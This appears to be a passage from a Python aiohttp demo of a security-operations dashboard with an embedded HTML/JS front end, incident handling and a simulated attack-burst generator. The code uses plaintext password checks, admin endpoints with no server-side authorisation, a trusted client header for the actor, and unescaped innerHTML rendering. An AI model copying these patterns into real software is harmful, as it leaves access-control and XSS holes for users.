          <div><div class="font-semibold text-slate-200 mb-1">Long-Term Hardening</div><ul class="list-disc list-inside text-slate-400 space-y-1">${pb.long_term_fixes.map(s=>`<li>${s}</li>`).join("")}</ul></div>
        ` : ""}
      </div>

      <div class="rounded-xl border border-slate-800 bg-slate-900/60 p-5 text-xs space-y-3">
        <h2 class="text-sm font-semibold text-slate-200">Response & Resolution</h2>
        <textarea id="res-notes" rows="3" class="w-full rounded-lg border border-slate-700 bg-slate-950 p-3 text-slate-100" placeholder="Resolution notes...">${inc.resolution_notes || ""}</textarea>
        ${inc.status !== "RESOLVED" ? `<button onclick="resolveIncident('${inc.id}')" class="rounded-lg bg-emerald-500 px-3.5 py-2 font-semibold text-slate-950 hover:bg-emerald-400">Mark Resolved</button>` : `<div class="text-emerald-400">Resolved at ${new Date(inc.resolved_at).toLocaleString()}</div>`}
        <div class="border-t border-slate-800 pt-3">
          <div class="mb-2 font-semibold text-slate-200">Audit Timeline</div>
          <div class="space-y-2">${inc.audit_logs.map(a => `<div class="border-l-2 border-slate-700 pl-3"><span class="font-semibold text-slate-200">${a.action}</span> by ${a.actor_username}</div>`).join("")}</div>
        </div>
      </div>
    </div>
  </div>`;
}

function renderRulesAdmin() {
  return `
  <div class="space-y-6">
    <div><h1 class="text-xl font-semibold text-slate-100">Detection Rules & Simulator</h1><p class="text-sm text-slate-400">Manage threshold rules and trigger live attack bursts.</p></div>
    <div class="flex flex-wrap items-center justify-between gap-4 rounded-xl border border-slate-800 bg-slate-900/60 p-5">
      <div><div class="text-sm font-semibold text-slate-200">Attack Simulator Controls</div><div class="text-xs text-slate-400">Current mode: <span class="font-mono text-cyan-300">${state.simMode}</span></div></div>
      <div class="flex flex-wrap gap-2 text-xs">
        ${["idle","normal","spike"].map(m => `<button onclick="setSimMode('${m}', false)" class="rounded-lg border px-3 py-1.5 capitalize ${state.simMode===m?"border-cyan-500/50 bg-cyan-500/20 text-cyan-300":"border-slate-700 bg-slate-950 text-slate-300"}">${m}</button>`).join("")}
        <button onclick="triggerBurst()" class="rounded-lg bg-rose-500 px-3.5 py-1.5 font-semibold text-white hover:bg-rose-400">🔥 Trigger Attack Burst</button>
      </div>
    </div>
    <div class="overflow-x-auto rounded-xl border border-slate-800 bg-slate-900/60">
      <table class="w-full text-left text-xs">
        <thead class="border-b border-slate-800 bg-slate-900 text-slate-400"><tr><th class="px-4 py-3">Rule</th><th class="px-4 py-3">Type</th><th class="px-4 py-3">Condition</th><th class="px-4 py-3">Severity</th><th class="px-4 py-3">Status</th></tr></thead>
        <tbody class="divide-y divide-slate-800/70">
          ${state.rules.map(r => `<tr><td class="px-4 py-3 font-medium text-slate-100">${r.name}</td><td class="px-4 py-3 font-mono text-cyan-300">${r.attack_type}</td><td class="px-4 py-3 font-mono">&gt;= ${r.threshold_count} in ${r.window_seconds}s</td><td class="px-4 py-3">${sevBadge(r.severity)}</td><td class="px-4 py-3"><button onclick="toggleRule('${r.id}')" class="rounded-full px-2.5 py-0.5 text-[11px] ${r.is_enabled?"bg-emerald-500/15 text-emerald-300":"bg-slate-800 text-slate-500"}">${r.is_enabled?"Enabled":"Disabled"}</button></td></tr>`).join("")}
        </tbody>
      </table>
    </div>
  </div>`;
}

function renderUsersAdmin() {
  return `
  <div class="space-y-6">
    <div><h1 class="text-xl font-semibold text-slate-100">Users & RBAC Management</h1><p class="text-sm text-slate-400">Active SOC Sentinel user accounts.</p></div>
    <div class="overflow-x-auto rounded-xl border border-slate-800 bg-slate-900/60">
      <table class="w-full text-left text-xs">
        <thead class="border-b border-slate-800 bg-slate-900 text-slate-400"><tr><th class="px-4 py-3">Username</th><th class="px-4 py-3">Email</th><th class="px-4 py-3">Role</th><th class="px-4 py-3">Status</th></tr></thead>
        <tbody class="divide-y divide-slate-800/70">
          ${state.users.map(u => `<tr><td class="px-4 py-3 font-medium text-slate-100">${u.username}</td><td class="px-4 py-3 text-slate-400">${u.email}</td><td class="px-4 py-3"><span class="rounded border px-2 py-0.5 text-[11px] font-semibold ${u.role==="ADMIN"?"border-purple-500/40 bg-purple-500/15 text-purple-300":"border-cyan-500/40 bg-cyan-500/15 text-cyan-300"}">${u.role}</span></td><td class="px-4 py-3 text-emerald-300">${u.is_active?"Active":"Disabled"}</td></tr>`).join("")}
        </tbody>
      </table>
    </div>
  </div>`;
}

function setTab(t) { state.tab = t; state.selectedIncidentId = null; render(); }
function openIncident(id) { state.tab = "incidents"; state.selectedIncidentId = id; render(); }
async function claimIncident(id) {
  await api(`/incidents/${id}`, { method: "PATCH", body: JSON.stringify({ assigned_to: state.user.id, status: "IN_PROGRESS" }) });
  await refreshAll(); render();
}
async function resolveIncident(id) {
  const notes = document.getElementById("res-notes")?.value || "";
  await api(`/incidents/${id}`, { method: "PATCH", body: JSON.stringify({ status: "RESOLVED", resolution_notes: notes }) });
  await refreshAll(); render();
}
async function setSimMode(mode, burst) {
  await api("/admin/simulator/mode", { method: "POST", body: JSON.stringify({ mode, trigger_burst: burst }) });
  state.simMode = mode; await refreshAll(); render();
}
async function triggerBurst() { await setSimMode("spike", true); }
async function toggleRule(id) {
  const r = state.rules.find(x => x.id === id);
  await api(`/admin/rules/${id}`, { method: "PATCH", body: JSON.stringify({ is_enabled: !r.is_enabled }) });
  await refreshAll(); render();
}

function render() {
  const root = document.getElementById("app");
  if (!state.user) {
    root.innerHTML = renderLogin();
    document.getElementById("login-form")?.addEventListener("submit", (e) => {
      e.preventDefault();
      login(document.getElementById("login-user").value, document.getElementById("login-pass").value);
    });
    return;
  }

  const nav = [
    ["overview", "Overview", false],
    ["logs", "Live Logs", false],
    ["incidents", "Incidents", false],
    ["rules", "Rules & Simulator", true],
    ["users", "Users & RBAC", true],
  ].filter(([,,adm]) => !adm || state.user.role === "ADMIN");

  let body = "";
  if (state.tab === "overview") body = renderOverview();
  else if (state.tab === "logs") body = renderLogs();
  else if (state.tab === "incidents") body = renderIncidents();
  else if (state.tab === "rules") body = renderRulesAdmin();
  else if (state.tab === "users") body = renderUsersAdmin();

  root.innerHTML = `
  <div class="flex min-h-screen bg-slate-950 text-slate-100">
    <aside class="flex w-64 shrink-0 flex-col border-r border-slate-800 bg-slate-900/70">
      <div class="flex items-center gap-3 border-b border-slate-800 px-5 py-4">
        <div class="flex h-9 w-9 items-center justify-center rounded-lg bg-cyan-500/15 text-cyan-400 font-bold">S</div>
        <div><div class="text-sm font-bold text-slate-100">SOC SENTINEL</div><div class="text-[11px] text-slate-400">Micro-SOC Command Center</div></div>
      </div>
      <nav class="flex-1 space-y-1 p-3">
        ${nav.map(([id,lbl]) => `<button onclick="setTab('${id}')" class="flex w-full items-center rounded-lg px-3 py-2.5 text-left text-sm font-medium ${state.tab===id?"bg-cyan-500/15 text-cyan-300":"text-slate-400 hover:bg-slate-800/70"}">${lbl}</button>`).join("")}
      </nav>
      <div class="border-t border-slate-800 p-4 text-xs">
        <div class="mb-2 flex items-center justify-between"><span class="font-medium text-slate-200">${state.user.username}</span><span class="rounded border px-2 py-0.5 text-[10px] font-semibold ${state.user.role==="ADMIN"?"border-purple-500/40 text-purple-300":"border-cyan-500/40 text-cyan-300"}">${state.user.role}</span></div>
        <button onclick="state.user=null;render()" class="w-full rounded-lg border border-slate-700 py-1.5 text-slate-300 hover:border-rose-500/50">Sign Out</button>
      </div>
    </aside>
    <div class="flex min-w-0 flex-1 flex-col">
      <header class="flex h-14 items-center justify-between border-b border-slate-800 bg-slate-900/40 px-6 text-xs">
        <div class="flex items-center gap-2"><span class="h-2 w-2 rounded-full ${state.wsConnected?"bg-emerald-400":"bg-amber-400"}"></span><span class="${state.wsConnected?"text-emerald-400":"text-amber-400"} font-medium">${state.wsConnected?"Live Stream Connected":"Connecting Stream..."}</span></div>
        <div class="text-slate-500">Team Estus — DEV OR DIE</div>
      </header>
      ${state.spikeAlert ? `<div class="flex items-center justify-between border-b border-rose-500/40 bg-rose-500/15 px-6 py-2.5 text-xs text-rose-200"><span><strong>ANOMALY SPIKE DETECTED:</strong> ${state.spikeAlert.current_rate} events/min (baseline ${state.spikeAlert.baseline_mean}/min, z-score ${state.spikeAlert.z_score})</span><button onclick="state.spikeAlert=null;render()" class="text-rose-300">✕</button></div>` : ""}
      <main class="flex-1 p-6">${body}</main>
    </div>
  </div>`;
}

render();
</script>
</body>
</html>"""


async def index_handler(request):
    return web.Response(text=HTML_PAGE, content_type="text/html")


async def login_handler(request):
    body = await request.json()
    u = next((x for x in STATE.users if x["username"] == body.get("username") and x["password"] == body.get("password")), None)
    if not u:
        return web.json_response({"detail": "Invalid credentials"}, status=401)
    return web.json_response({"user": {k: v for k, v in u.items() if k != "password"}})


async def summary_handler(request):
    return web.json_response(STATE.summary())


async def logs_handler(request):
    return web.json_response({"count": len(STATE.logs), "results": STATE.logs})


async def incidents_handler(request):
    return web.json_response({"count": len(STATE.incidents), "results": STATE.incidents})


async def incident_patch_handler(request):
    inc_id = request.match_info["id"]
    inc = next((i for i in STATE.incidents if i["id"] == inc_id), None)
    if not inc:
        return web.json_response({"detail": "Not found"}, status=404)
    body = await request.json()
    actor = request.headers.get("X-Demo-User", "analyst")
    if "assigned_to" in body:
        u = next((x for x in STATE.users if x["id"] == body["assigned_to"]), None)
        inc["assigned_to"] = u["id"] if u else None
        inc["assigned_to_username"] = u["username"] if u else None
        inc["audit_logs"].append({"action": "ASSIGNED", "actor_username": actor, "created_at": datetime.now(timezone.utc).isoformat()})
    if "status" in body:
        inc["status"] = body["status"]
        if body["status"] == "IN_PROGRESS" and not inc["acknowledged_at"]:
            inc["acknowledged_at"] = datetime.now(timezone.utc).isoformat()
        if body["status"] == "RESOLVED":
            inc["resolved_at"] = datetime.now(timezone.utc).isoformat()
        inc["audit_logs"].append({"action": "STATUS_CHANGED", "actor_username": actor, "created_at": datetime.now(timezone.utc).isoformat()})
    if "resolution_notes" in body:
        inc["resolution_notes"] = body["resolution_notes"]
    return web.json_response(inc)


async def rules_handler(request):
    return web.json_response(STATE.rules)


async def rule_patch_handler(request):
    rule_id = request.match_info["id"]
    r = next((x for x in STATE.rules if x["id"] == rule_id), None)
    if not r:
        return web.json_response({"detail": "Not found"}, status=404)
    body = await request.json()
    if "is_enabled" in body:
        r["is_enabled"] = bool(body["is_enabled"])
    return web.json_response(r)


async def users_handler(request):
    return web.json_response([{k: v for k, v in u.items() if k != "password"} for u in STATE.users])


async def sim_mode_handler(request):
    body = await request.json()
    STATE.sim_mode = body.get("mode", "normal")
    if body.get("trigger_burst"):
        g = random.choice(GEO_POOL)
        for _ in range(10):
            log = STATE.generate_and_ingest(random.choice(["BRUTE_FORCE", "SQLI", "XSS"]), g)
            await broadcast("log.new", log)
        await broadcast("anomaly.spike", {"current_rate": 84, "baseline_mean": 14.2, "z_score": 4.9})
        await broadcast("metrics.tick", STATE.summary())
    return web.json_response({"mode": STATE.sim_mode})


async def ws_handler(request):
    ws = web.WebSocketResponse()
    await ws.prepare(request)
    STATE.ws_clients.add(ws)
    await ws.send_str(json.dumps({"event": "connection.ready", "data": {}}))
    try:
        async for msg in ws:
            if msg.type == WSMsgType.ERROR:
                break
    finally:
        STATE.ws_clients.discard(ws)
    return ws


async def on_startup(app):
    app["sim_task"] = asyncio.create_task(simulator_loop(app))


async def on_cleanup(app):
    app["sim_task"].cancel()
    await app["sim_task"]


def create_app() -> web.Application:
    app = web.Application()
    app.on_startup.append(on_startup)
    app.on_cleanup.append(on_cleanup)
    app.router.add_get("/", index_handler)
    app.router.add_get("/ws/soc/", ws_handler)
    app.router.add_post("/api/v1/auth/login", login_handler)
    app.router.add_get("/api/v1/analytics/summary", summary_handler)
    app.router.add_get("/api/v1/logs", logs_handler)
    app.router.add_get("/api/v1/incidents", incidents_handler)
    app.router.add_patch("/api/v1/incidents/{id}", incident_patch_handler)
    app.router.add_get("/api/v1/admin/rules", rules_handler)
    app.router.add_patch("/api/v1/admin/rules/{id}", rule_patch_handler)
    app.router.add_get("/api/v1/admin/users", users_handler)
    app.router.add_post("/api/v1/admin/simulator/mode", sim_mode_handler)
    return app


if __name__ == "__main__":
    print(f"SOC Sentinel Live Demo running at http://localhost:{PORT}")
    web.run_app(create_app(), host="127.0.0.1", port=PORT)
